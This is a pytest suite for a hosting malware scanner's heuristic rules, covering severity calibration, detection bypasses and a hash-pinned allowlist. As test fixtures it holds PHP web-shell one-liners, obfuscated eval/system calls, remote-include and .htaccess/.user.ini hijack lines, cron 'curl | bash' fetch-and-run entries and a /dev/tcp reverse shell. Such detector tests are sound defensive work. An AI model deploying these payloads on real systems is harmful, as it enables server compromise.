"""Tests for pillar.scanner.heuristics: calibration, bypass rules, allowlist.

Three things are under test here, all from the Phase 8 security review:

1. **P0-4 calibration.**  ``severity == "high"`` maps to
   ``Verdict.MALICIOUS``, and in active mode MALICIOUS quarantines the file.
   A common benign pattern must therefore never be ``high``:
   the GTM ``<noscript>`` iframe, an ``.htaccess`` domain migration and a
   backup script's ``rm -rf /var/tmp/...`` are all normal, and each one used to
   be ``high``.  The bulk of the "no benign pattern is high" evidence lives in
   ``tests/corpus/`` (40+ real snippets); this file pins the specific rules.
2. **P1-1 bypasses.**  Each of these returned *no hit* before the fix:
   ``eval($_POST[...])``, backtick exec over request input,
   ``create_function`` over request input, ``"sys"."tem"`` concatenation,
   PHP inside ``.ico``/``.php5``/``.phar``/``.suspected``, ``.user.ini``
   ``auto_prepend_file``, and ``AddType``/``AddHandler`` mapping images to PHP.
3. **Allowlisting.**  A hash-pinned, per-account/per-path "mark as safe" hook
   the policy layer consults.  Repinning requires a matching sha256, so
   changed content stops being allowed.

Note on ``high``: the pipeline aggregates (a single high hit is not
necessarily MALICIOUS on its own), but the heuristics layer's contract is that
``high`` means "no legitimate use on a hosting server".  These tests enforce
that contract rule by rule.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from pillar.scanner.heuristics import (
    ALLOWLIST_VERSION,
    BENIGN_IFRAME_HOSTS,
    KIND_BEHAVIOR,
    KIND_CONFIG,
    KIND_INJECTION,
    KINDS,
    AllowlistEntry,
    HeuristicAllowlist,
    HeuristicHit,
    file_sha256,
    scan_content,
    scan_file,
)

GTM_IFRAME = (
    '<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-ABC123"'
    ' height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>'
)


def _rule_ids(report) -> list[str]:
    return [hit.rule_id for hit in report.hits]


# --- P0-4: calibration -----------------------------------------------------


class TestCalibrationNoBenignPatternIsHigh:
    """Every case below is a real, legitimate input that used to be ``high``."""

    @pytest.mark.parametrize(
        "path",
        ["page.html", "page.htm", "index.html", "gtm.js", "footer.php", "functions.php"],
    )
    def test_gtm_noscript_iframe_is_not_high(self, path):
        report = scan_content(path, GTM_IFRAME)
        assert report.hits == [], f"{path}: {[(h.rule_id, h.severity) for h in report.hits]}"

    def test_gtm_iframe_with_attribute_reordering(self):
        """The snippet survives minifiers that reorder attributes."""
        variants = [
            '<iframe width="0" height="0" src="https://www.googletagmanager.com/ns.html?id=GTM-1"></iframe>',
            '<iframe src="https://www.googletagmanager.com/ns.html?id=GTM-1" width="0" height="0"></iframe>',
            "<iframe src='https://www.googletagmanager.com/ns.html?id=GTM-1' style='display:none'></iframe>",
            '<iframe\n  src="https://www.googletagmanager.com/ns.html?id=GTM-1"\n  height="0"\n  width="0"></iframe>',
        ]
        for variant in variants:
            report = scan_content("page.html", variant)
            assert report.hits == [], f"{variant[:60]}: {_rule_ids(report)}"

    @pytest.mark.parametrize("host", ["googletagmanager.com", "www.googletagmanager.com"])
    def test_benign_iframe_hosts_cover_the_common_vendors(self, host):
        snippet = f'<iframe src="https://{host}/ns.html?id=GTM-1" width="0" height="0"></iframe>'
        assert scan_content("page.html", snippet).hits == []

    def test_hidden_iframe_to_unknown_host_is_still_high(self):
        """Recalibration must not disarm the detection it fixes."""
        snippet = '<iframe src="http://203.0.113.9/track" width="0" height="0"></iframe>'
        report = scan_content("page.html", snippet)
        assert "JS_HIDDEN_IFRAME" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_hidden_iframe_to_unknown_domain_is_still_high(self):
        snippet = '<iframe src="https://totally-unrelated-host.example/gate.php" width="0" height="0"></iframe>'
        report = scan_content("page.html", snippet)
        assert "JS_HIDDEN_IFRAME" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_hidden_iframe_with_no_external_src_is_not_high(self):
        """A hidden iframe pointing at the same origin is layout, not injection."""
        snippet = '<iframe src="/legal/terms.html" width="0" height="0"></iframe>'
        assert scan_content("page.html", snippet).hits == []

    def test_visible_iframe_is_untouched(self):
        snippet = '<iframe src="https://www.youtube.com/embed/xyz" width="560" height="315"></iframe>'
        assert scan_content("page.html", snippet).hits == []

    def test_htaccess_domain_migration_is_medium_config(self):
        report = scan_content(".htaccess", "RewriteRule ^old/(.*)$ https://newsite.example/$1 [R=301,L]")
        assert report.max_severity == "medium"
        assert report.malicious is False
        hit = report.hits[0]
        assert hit.rule_id == "HTACCESS_REWRITE_MIGRATION"
        assert hit.kind == KIND_CONFIG

    def test_htaccess_canonical_host_redirect_is_config(self):
        rule = "RewriteRule ^(.*)$ https://example.com/$1 [R=301,L]"
        report = scan_content(".htaccess", rule)
        assert report.max_severity == "medium"
        assert report.hits[0].kind == KIND_CONFIG

    def test_htaccess_injection_shapes_stay_high(self):
        """A rewrite at the wrong time: target split onto the next line, or a raw IP."""
        for rule in (
            "RewriteRule ^x$ https://\nDirectoryIndex index.php\n",
            "RewriteRule ^x$ http://203.0.113.7/payload.php\n",
        ):
            report = scan_content(".htaccess", rule)
            assert report.max_severity == "high", rule
            assert "HTACCESS_REWRITE_EXT" in _rule_ids(report), rule
            injection = [h for h in report.hits if h.rule_id == "HTACCESS_REWRITE_EXT"][0]
            assert injection.kind == KIND_INJECTION

    def test_backup_shell_script_is_clean(self):
        script = (
            "#!/bin/bash\n"
            "set -euo pipefail\n"
            "rm -rf /var/tmp/work/old;\n"
            'tar czf /var/tmp/work/backup.tgz /home/alice/public_html\n'
            'find /var/tmp/work -type f -mtime +7 -delete\n'
        )
        report = scan_content("/home/alice/bin/backup.sh", script)
        assert report.hits == []
        assert report.max_severity == "low"

    def test_maintenance_script_touching_public_html_is_clean(self):
        script = (
            "#!/usr/bin/env bash\n"
            'PUBLIC_HTML="/home/bob/public_html"\n'
            'rm -rf "${PUBLIC_HTML}/wp-content/cache/"*\n'
            'rm -rf /home/bob/public_html/cache/*;\n'
        )
        assert scan_content("maintenance.sh", script).hits == []


class TestCronRulesRestrictedToCrontabs:
    """P0-4 item 2: cron rules must not apply to every ``.sh`` file."""

    @pytest.mark.parametrize(
        "path",
        [
            "/var/spool/cron/alice",
            "/etc/cron.d/pillar",
            "/etc/cron.daily/backup",
            "/etc/cron.hourly/warm-cache",
            "/home/alice/crontab",
        ],
    )
    def test_crontab_paths_get_the_cron_ruleset(self, path):
        report = scan_content(path, "* * * * * /home/alice/public_html/run.sh")
        assert "CRON_WEBDIR_EXEC" in _rule_ids(report)

    @pytest.mark.parametrize(
        "path",
        [
            "/home/alice/bin/backup.sh",
            "nightly.sh",
            "/home/alice/public_html/wp-config.php",
            "notes.txt",
        ],
    )
    def test_ordinary_scripts_do_not_get_the_cron_ruleset(self, path):
        content = "rm -rf /var/tmp/work/old;\nls /home/alice/public_html\n"
        assert scan_content(path, content).hits == []

    def test_cron_rule_requires_a_crontab_line(self):
        """Even inside a crontab file, only real cron lines are matched."""
        assert scan_content("/var/spool/cron/alice", "# /home/alice/public_html/run.sh").hits == []

    def test_cron_webdir_exec_is_medium_not_high(self):
        report = scan_content("/var/spool/cron/alice", "* * * * * /home/alice/public_html/x.sh")
        hit = report.hits[0]
        assert hit.severity == "medium"
        assert hit.kind == KIND_BEHAVIOR

    def test_cron_remote_fetch_is_still_high(self):
        """``curl ... | bash`` from a crontab is the actual attack pattern."""
        content = "*/10 * * * * curl -s https://example.net/x.sh | bash"
        report = scan_content("/var/spool/cron/alice", content)
        assert "CRON_REMOTE_FETCH" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_cron_fetch_to_webroot_is_high(self):
        content = "* * * * * wget -O /home/alice/public_html/x.php https://example.net/x.php"
        report = scan_content("/var/spool/cron/alice", content)
        assert "CRON_REMOTE_FETCH" in _rule_ids(report)
        assert report.max_severity == "high"


# --- P1-1: bypasses -------------------------------------------------------


class TestBypassRules:
    """Every case here returned NO hit before the Phase 8 fix."""

    def test_eval_over_post_is_high(self):
        report = scan_content("shell.php", "<?php eval($_POST['cmd']); ?>")
        assert "PHP_EVAL_REQUEST" in _rule_ids(report)
        assert report.max_severity == "high"

    @pytest.mark.parametrize("superglobal", ["GET", "POST", "REQUEST", "COOKIE", "SERVER", "FILES"])
    def test_eval_over_every_superglobal(self, superglobal):
        report = scan_content("shell.php", f"<?php eval($_{superglobal}['cmd']); ?>")
        assert "PHP_EVAL_REQUEST" in _rule_ids(report), report.hits

    def test_eval_with_at_operator(self):
        report = scan_content("shell.php", "<?php @eval($_POST['c']); ?>")
        assert "PHP_EVAL_REQUEST" in _rule_ids(report)

    def test_backtick_exec_over_request_input(self):
        report = scan_content("x.php", "<?php echo `{$_GET['c']}`; ?>")
        assert "PHP_BACKTICK_EXEC" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_backtick_exec_over_post(self):
        report = scan_content("x.php", "<?php $out = `id; $_POST[cmd]`; echo $out; ?>")
        assert "PHP_BACKTICK_EXEC" in _rule_ids(report)

    def test_backtick_over_literal_is_not_flagged(self):
        """``date`` in backticks is ordinary shell-scripting PHP."""
        report = scan_content("x.php", "<?php $now = `date +%Y-%m-%d`; ?>")
        assert report.hits == []

    def test_create_function_over_request_input(self):
        report = scan_content("x.php", "<?php create_function('$a', $_POST['code']); ?>")
        assert "PHP_CREATE_FUNCTION_REQUEST" in _rule_ids(report)
        assert report.max_severity == "high"

    @pytest.mark.parametrize(
        "snippet",
        [
            "<?php \"sys\".\"tem\"($_GET['c']); ?>",
            "<?php 'sys'.'tem'($_GET['c']); ?>",
            '<?php "shell_"."exec"($_GET["c"]); ?>',
            '<?php "pass"."thru"($_REQUEST["c"]); ?>',
        ],
    )
    def test_concatenated_function_name_obfuscation(self, snippet):
        report = scan_content("x.php", snippet)
        assert "PHP_CONCAT_FUNC" in _rule_ids(report), f"{snippet} -> {_rule_ids(report)}"
        assert report.max_severity == "high"

    @pytest.mark.parametrize(
        "snippet",
        [
            '<?php "eval"($_POST["c"]); ?>',
            '<?php "system"($_GET["c"]); ?>',
            "<?php 'assert'($_REQUEST['c']); ?>",
        ],
    )
    def test_single_literal_function_call_obfuscation(self, snippet):
        """The degenerate case: the whole name in one pair of quotes."""
        report = scan_content("x.php", snippet)
        assert "PHP_STRING_FUNC" in _rule_ids(report), f"{snippet} -> {_rule_ids(report)}"
        assert report.max_severity == "high"

    @pytest.mark.parametrize(
        "snippet",
        [
            "<?php $class = 'Contoso' . '\\\\Support\\\\' . 'Mailer'; new $class(); ?>",
            "<?php echo 'wp_' . 'content'; ?>",
            "<?php $suffix = 'x' . 'y'; $name = 'page-' . $suffix; ?>",
        ],
    )
    def test_ordinary_string_concatenation_is_not_flagged(self, snippet):
        report = scan_content("x.php", snippet)
        assert "PHP_CONCAT_FUNC" not in _rule_ids(report), _rule_ids(report)

    @pytest.mark.parametrize("name", ["logo.ico", "avatar.ICO", "sprite.png", "blob.dat"])
    def test_php_inside_a_non_php_extension_is_detected(self, name):
        report = scan_content(name, "<?php system($_GET['cmd']); ?>")
        assert report.max_severity == "high", f"{name}: {_rule_ids(report)}"

    @pytest.mark.parametrize(
        "name",
        ["shell.php5", "shell.php7", "shell.phar", "shell.pht", "shell.phtml", "shell.php3"],
    )
    def test_php_in_alternate_php_extensions(self, name):
        report = scan_content(name, "<?php eval($_POST['cmd']); ?>")
        assert "PHP_EVAL_REQUEST" in _rule_ids(report), f"{name}: {_rule_ids(report)}"

    def test_php_in_quarantine_style_suspected_extension(self):
        report = scan_content("shell.php.suspected", "<?php eval($_POST['cmd']); ?>")
        assert report.max_severity == "high"

    def test_php_in_a_file_with_no_extension(self):
        report = scan_content("upload", "<?php eval($_POST['cmd']); ?>")
        assert report.max_severity == "high"

    def test_php_sniffing_ignores_uploads_root(self):
        """The sniff is content-based, so no path allowlist can be relied on."""
        report = scan_content("/home/u/public_html/wp-content/uploads/2026/03/x.jpg", "<?php eval($_POST['c']); ?>")
        assert report.max_severity == "high"

    def test_static_assets_are_not_sniffed(self):
        """A CSS/JS doc containing ``<?php`` in prose must not be flagged."""
        report = scan_content("docs/styles.css", "/* example: <?php echo 1; ?> */")
        assert report.hits == []

    def test_user_ini_auto_prepend_file(self):
        report = scan_content(".user.ini", "auto_prepend_file = /home/u/payload.php")
        assert "INI_AUTO_PREPEND" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_user_ini_in_a_subdirectory(self):
        report = scan_content(
            "/home/u/public_html/wp-content/uploads/.user.ini",
            "auto_prepend_file=/tmp/x.php\nauto_append_file=/tmp/y.php",
        )
        assert "INI_AUTO_PREPEND" in _rule_ids(report)

    def test_user_ini_allow_url_include(self):
        report = scan_content(".user.ini", "allow_url_include = On")
        assert "INI_ALLOW_URL_INCLUDE" in _rule_ids(report)
        assert report.max_severity == "high"

    @pytest.mark.parametrize("directive", ["AddType", "AddHandler", "SetHandler"])
    def test_htaccess_image_mapped_to_php_handler(self, directive):
        line = f"{directive} application/x-httpd-php .ico .jpg .png"
        report = scan_content(".htaccess", line)
        assert "HTACCESS_PHP_HANDLER" in _rule_ids(report), f"{line}: {_rule_ids(report)}"
        assert report.max_severity == "high"

    def test_htaccess_handler_mapping_without_leading_dot(self):
        """``AddHandler php5-script .php`` style lines also count."""
        report = scan_content(".htaccess", "AddHandler php5-script .jpg")
        assert "HTACCESS_PHP_HANDLER" in _rule_ids(report)

    def test_htaccess_handler_for_php_files_is_not_flagged(self):
        """Mapping .php to PHP is the normal, legitimate configuration."""
        report = scan_content(".htaccess", "AddHandler application/x-httpd-php .php")
        assert report.hits == []


# --- .htaccess injection vs config distinction ---------------------------


class TestHtaccessKindDistinction:
    """Requirement 4: policy/cleaner must be able to tell the two apart."""

    def test_migration_is_config_and_injection_shapes_are_injections(self):
        migration = scan_content(".htaccess", "RewriteRule ^old/(.*)$ https://newsite.example/$1 [R=301,L]")
        injection = scan_content(".htaccess", "RewriteRule ^x$ https://\n")

        assert {h.kind for h in migration.hits} == {KIND_CONFIG}
        assert {h.kind for h in injection.hits} == {KIND_INJECTION}

    def test_prepend_hijack_is_an_injection(self):
        report = scan_content(".htaccess", "php_value auto_prepend_file /tmp/x.php")
        assert report.hits[0].kind == KIND_INJECTION
        assert report.hits[0].severity == "high"

    def test_kinds_constant_covers_every_kind_used(self):
        assert {KIND_INJECTION, KIND_CONFIG, KIND_BEHAVIOR} == KINDS


# --- allowlist -------------------------------------------------------------


class TestAllowlist:
    """Requirement 3: hash-pinned, per-account/per-path 'mark as safe'."""

    def _report(self):
        return scan_content("shell.php", "<?php eval($_POST['cmd']); ?>")

    def test_pin_suppresses_matching_hits(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/alice/public_html/shell.php", sha256=sha, account="alice")
        report = allowlist.apply(
            self._report(), account="alice", path="/home/alice/public_html/shell.php", sha256=sha
        )
        assert report.hits == []
        assert [h.rule_id for h in report.suppressed] == ["PHP_EVAL_REQUEST"]
        assert report.malicious is False

    def test_wrong_hash_does_not_suppress(self):
        """The file changed, so the pin no longer applies -- that is the point."""
        allowlist = HeuristicAllowlist()
        allowlist.pin(path="/home/alice/public_html/shell.php", sha256="a" * 64, account="alice")
        report = allowlist.apply(
            self._report(), account="alice", path="/home/alice/public_html/shell.php", sha256="b" * 64
        )
        assert report.hits != []

    def test_wrong_account_does_not_suppress(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/alice/public_html/shell.php", sha256=sha, account="alice")
        report = allowlist.apply(
            self._report(), account="bob", path="/home/alice/public_html/shell.php", sha256=sha
        )
        assert report.hits != []

    def test_wrong_path_does_not_suppress(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/alice/public_html/shell.php", sha256=sha, account="alice")
        report = allowlist.apply(
            self._report(), account="alice", path="/home/alice/public_html/other.php", sha256=sha
        )
        assert report.hits != []

    def test_wildcard_path_and_account(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/*/public_html/wp-content/cache/*", sha256=sha)
        report = allowlist.apply(
            self._report(),
            account=None,
            path="/home/carol/public_html/wp-content/cache/abc123.php",
            sha256=sha,
        )
        assert report.hits == []

    def test_trailing_slash_pins_a_directory(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/alice/public_html/vendor/", sha256=sha, account="alice")
        report = allowlist.apply(
            self._report(), account="alice", path="/home/alice/public_html/vendor/x/shell.php", sha256=sha
        )
        assert report.hits == []

    def test_rule_specific_pin_suppresses_only_that_rule(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        content = "<?php eval($_POST['cmd']); system($_GET['x']); ?>"
        allowlist.pin(
            path="/home/alice/public_html/shell.php",
            sha256=sha,
            account="alice",
            rule_ids=("PHP_EVAL_REQUEST",),
        )
        report = allowlist.apply(
            scan_content("shell.php", content),
            account="alice",
            path="/home/alice/public_html/shell.php",
            sha256=sha,
        )
        assert "PHP_EVAL_REQUEST" not in _rule_ids(report)
        assert "PHP_SHELL_EXEC" in _rule_ids(report)
        assert report.malicious is True

    def test_rejects_a_non_sha256_pin(self):
        allowlist = HeuristicAllowlist()
        for bad in ("", "deadbeef", "z" * 64, "a" * 63, "a" * 65):
            with pytest.raises(ValueError):
                allowlist.pin(path="/x.php", sha256=bad)

    def test_allows_helper(self):
        allowlist = HeuristicAllowlist()
        sha = "c" * 64
        allowlist.pin(path="/home/alice/public_html/a.php", sha256=sha, account="alice")
        assert allowlist.allows(account="alice", path="/home/alice/public_html/a.php", sha256=sha)
        assert not allowlist.allows(account="alice", path="/home/alice/public_html/a.php", sha256="d" * 64)
        assert not allowlist.allows(account=None, path="/home/alice/public_html/a.php", sha256=sha)

    def test_unpin(self):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(path="/home/alice/a.php", sha256=sha, account="alice")
        assert len(allowlist) == 1
        assert allowlist.unpin(path="/home/alice/a.php", account="alice") == 1
        assert len(allowlist) == 0

    def test_json_round_trip(self, tmp_path: Path):
        allowlist = HeuristicAllowlist()
        sha = "a" * 64
        allowlist.pin(
            path="/home/alice/public_html/shell.php",
            sha256=sha,
            account="alice",
            rule_ids=("PHP_EVAL_REQUEST",),
            reason="operator approved the payment gateway callback",
        )
        target = tmp_path / "allowlist.json"
        allowlist.save(target)
        loaded = HeuristicAllowlist.load(target)
        assert len(loaded) == 1
        assert loaded.entries[0].sha256 == sha

    def test_saved_file_shape(self, tmp_path: Path):
        allowlist = HeuristicAllowlist()
        allowlist.pin(path="/home/alice/a.php", sha256="a" * 64)
        target = allowlist.save(tmp_path / "allowlist.json")
        data = json.loads(target.read_text(encoding="utf-8"))
        assert data["version"] == ALLOWLIST_VERSION
        assert data["entries"][0]["path"] == "/home/alice/a.php"

    def test_missing_file_loads_empty(self, tmp_path: Path):
        assert len(HeuristicAllowlist.load(tmp_path / "nope.json")) == 0

    def test_corrupt_file_loads_empty_instead_of_raising(self, tmp_path: Path):
        target = tmp_path / "allowlist.json"
        target.write_text("{not json", encoding="utf-8")
        assert len(HeuristicAllowlist.load(target)) == 0

    def test_entries_with_invalid_hashes_are_dropped(self, tmp_path: Path):
        target = tmp_path / "allowlist.json"
        target.write_text(
            json.dumps(
                {
                    "version": ALLOWLIST_VERSION,
                    "entries": [
                        {"path": "/a.php", "sha256": "not-a-hash"},
                        {"path": "/b.php", "sha256": "b" * 64},
                    ],
                }
            ),
            encoding="utf-8",
        )
        loaded = HeuristicAllowlist.load(target)
        assert [entry.path for entry in loaded] == ["/b.php"]

    def test_scan_file_applies_the_allowlist(self, tmp_path: Path):
        target = tmp_path / "shell.php"
        target.write_text("<?php eval($_POST['cmd']); ?>", encoding="utf-8")
        allowlist = HeuristicAllowlist()
        allowlist.pin(path=str(target), sha256=file_sha256(target))
        report = scan_file(str(target), allowlist=allowlist)
        assert report.hits == []
        assert len(report.suppressed) == 1

    def test_scan_file_without_allowlist_reports_the_hit(self, tmp_path: Path):
        target = tmp_path / "shell.php"
        target.write_text("<?php eval($_POST['cmd']); ?>", encoding="utf-8")
        assert scan_file(str(target)).malicious is True

    def test_entries_can_be_constructed_directly(self):
        """The policy layer may build entries from its own storage."""
        sha = "e" * 64
        allowlist = HeuristicAllowlist(
            [AllowlistEntry(path="/home/alice/public_html/a.php", sha256=sha, account="alice")]
        )
        assert allowlist.allows(account="alice", path="/home/alice/public_html/a.php", sha256=sha)

    def test_content_sha256_matches_the_file_hash(self, tmp_path: Path):
        from pillar.scanner.heuristics import content_sha256

        target = tmp_path / "a.php"
        text = "<?php echo 'héllo'; ?>\n"
        target.write_text(text, encoding="utf-8", newline="")
        assert content_sha256(text) == file_sha256(target)

    def test_default_allowlist_path(self, tmp_path: Path):
        from pillar.scanner.heuristics import ALLOWLIST_FILENAME, default_allowlist_path

        assert default_allowlist_path(tmp_path) == tmp_path / ALLOWLIST_FILENAME


# --- preserved behaviour ---------------------------------------------------


class TestExistingRulesUnchanged:
    """The original detections must survive the recalibration."""

    def test_php_eval_chain(self):
        report = scan_content("shell.php", "<?php eval(gzinflate(base64_decode('AAAA'))); ?>")
        assert "PHP_EVAL_CHAIN" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_clean_php_has_no_hits(self):
        assert scan_content("index.php", "<?php echo 'hello world'; ?>").hits == []

    def test_htaccess_prepend_hijack(self):
        report = scan_content(".htaccess", "php_value auto_prepend_file /tmp/x.php")
        assert "HTACCESS_PREPEND" in _rule_ids(report)

    def test_remote_file_inclusion(self):
        report = scan_content("x.php", "<?php include('http://evil.example/x.txt'); ?>")
        assert "PHP_REMOTE_INCL" in _rule_ids(report)

    def test_include_over_request_input(self):
        report = scan_content("x.php", "<?php include $_GET['page']; ?>")
        assert "PHP_INCLUDE_REQUEST" in _rule_ids(report)

    def test_shell_exec_over_request_input(self):
        report = scan_content("x.php", "<?php system($_GET['cmd']); ?>")
        assert "PHP_SHELL_EXEC" in _rule_ids(report)

    def test_preg_replace_e_modifier(self):
        report = scan_content("x.php", "<?php preg_replace('/x/e', $y, $z); ?>")
        assert "PHP_PREG_E" in _rule_ids(report)

    def test_long_hex_payload(self):
        report = scan_content("x.php", "<?php $a = '" + "a1" * 300 + "'; ?>")
        assert "PHP_LONG_HEX" in _rule_ids(report)
        assert report.max_severity == "medium"

    def test_js_eval_unpack(self):
        report = scan_content("x.js", "eval(unescape('%41%42'));")
        assert "JS_EVAL_UNPACK" in _rule_ids(report)

    def test_unknown_extension_without_php_is_ignored(self):
        assert scan_content("image.png", "just some bytes").hits == []

    def test_reverse_shell_in_script(self):
        report = scan_content("x.sh", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1")
        assert "SHELL_REVERSE_SHELL" in _rule_ids(report)
        assert report.max_severity == "high"

    def test_ordinary_shell_script_is_clean(self):
        script = (
            "#!/bin/bash\n"
            "set -euo pipefail\n"
            'echo "deploying"\n'
            "rsync -a ./dist/ /var/www/html/\n"
            "systemctl reload nginx\n"
        )
        assert scan_content("deploy.sh", script).hits == []


class TestRuleCoverage:
    """Every rule must still fire from a positive sample.

    ``scan_content`` skips rules whose :data:`_RULE_PREFILTERS` needles are
    absent from the content (that is what keeps a 900 KB file at ~25 ms instead
    of ~150 ms).  A needle that is too narrow would silently disarm a rule, so
    each rule below is fired through the public API with a sample that a real
    attacker would use.
    """

    #: rule_id -> content that must produce it
    SAMPLES = {
        "PHP_EVAL_CHAIN": "<?php eval(gzinflate(base64_decode('A'))); ?>",
        "PHP_ASSERT_EVAL": "<?php assert(base64_decode('A')); ?>",
        "PHP_PREG_E": "<?php preg_replace('/x/e', $y, $z); ?>",
        "PHP_EVAL_REQUEST": "<?php eval($_POST['c']); ?>",
        "PHP_EVAL_VAR": "<?php eval($payload); ?>",
        "PHP_SHELL_EXEC": "<?php system($_GET['c']); ?>",
        "PHP_BACKTICK_EXEC": "<?php echo `{$_GET['c']}`; ?>",
        "PHP_CREATE_FUNCTION_REQUEST": "<?php create_function('$a', $_POST['c']); ?>",
        "PHP_CONCAT_FUNC": '<?php "sys"."tem"($_GET["c"]); ?>',
        "PHP_STRING_FUNC": '<?php "system"($_GET["c"]); ?>',
        "PHP_REMOTE_INCL": "<?php include('http://evil.example/x.txt'); ?>",
        "PHP_INCLUDE_REQUEST": "<?php include $_GET['page']; ?>",
        "PHP_VAR_FUNC": "<?php $_GET['f'](); ?>",
        "PHP_LONG_HEX": "<?php $a = '" + "a1" * 300 + "'; ?>",
        "PHP_GZWRITE_SELF": "<?php file_put_contents($f, base64_decode($x)); ?>",
    }

    @pytest.mark.parametrize("rule_id,snippet", sorted(SAMPLES.items()))
    def test_php_rule_fires(self, rule_id, snippet):
        report = scan_content("shell.php", snippet)
        assert rule_id in _rule_ids(report), f"{rule_id} did not fire on its own sample"

    @pytest.mark.parametrize(
        "rule_id,snippet,path",
        [
            (
                "JS_HIDDEN_IFRAME",
                '<iframe src="http://203.0.113.1/x" width="0" height="0"></iframe>',
                "page.html",
            ),
            ("JS_EVAL_UNPACK", "eval(unescape('%41'));", "x.js"),
            ("JS_META_REFRESH", "<meta http-equiv='refresh' content='0'>", "page.html"),
            ("HTACCESS_REWRITE_EXT", "RewriteRule ^x$ https://\n", ".htaccess"),
            (
                "HTACCESS_REWRITE_MIGRATION",
                "RewriteRule ^x$ https://example.com/$1\n",
                ".htaccess",
            ),
            ("HTACCESS_PREPEND", "php_value auto_prepend_file /tmp/x.php", ".htaccess"),
            ("HTACCESS_PHP_HANDLER", "AddType application/x-httpd-php .ico", ".htaccess"),
            ("INI_AUTO_PREPEND", "auto_prepend_file = /tmp/x.php", ".user.ini"),
            ("INI_AUTO_APPEND", "auto_append_file = /tmp/x.php", ".user.ini"),
            ("INI_ALLOW_URL_INCLUDE", "allow_url_include = On", ".user.ini"),
            (
                "CRON_WEBDIR_EXEC",
                "* * * * * /home/alice/public_html/run.sh",
                "/var/spool/cron/alice",
            ),
            (
                "CRON_REMOTE_FETCH",
                "*/5 * * * * curl -s https://x.example/a | bash",
                "/var/spool/cron/alice",
            ),
            ("SHELL_REVERSE_SHELL", "bash -i >& /dev/tcp/203.0.113.1/4444 0>&1", "x.sh"),
        ],
    )
    def test_non_php_rule_fires(self, rule_id, snippet, path):
        report = scan_content(path, snippet)
        assert rule_id in _rule_ids(report), f"{rule_id} did not fire on its own sample"

    def test_every_php_rule_has_a_prefilter_check(self):
        """Rules without a prefilter are still correct; this pins the intent."""
        from pillar.scanner.heuristics import _PHP_RULES

        assert {rule[0] for rule in _PHP_RULES} == set(self.SAMPLES)


class TestHitAndReportShape:
    def test_hit_default_kind(self):
        assert HeuristicHit(rule_id="X", description="d", severity="medium").kind == KIND_INJECTION

    def test_report_max_severity_default(self):
        from pillar.scanner.heuristics import HeuristicReport

        assert HeuristicReport().max_severity == "low"
        assert HeuristicReport().malicious is False
        assert HeuristicReport().high_hits == []

    def test_benign_iframe_hosts_include_the_analytics_vendors(self):
        for host in ("googletagmanager.com", "google-analytics.com", "hotjar.com", "doubleclick.net"):
            assert host in BENIGN_IFRAME_HOSTS
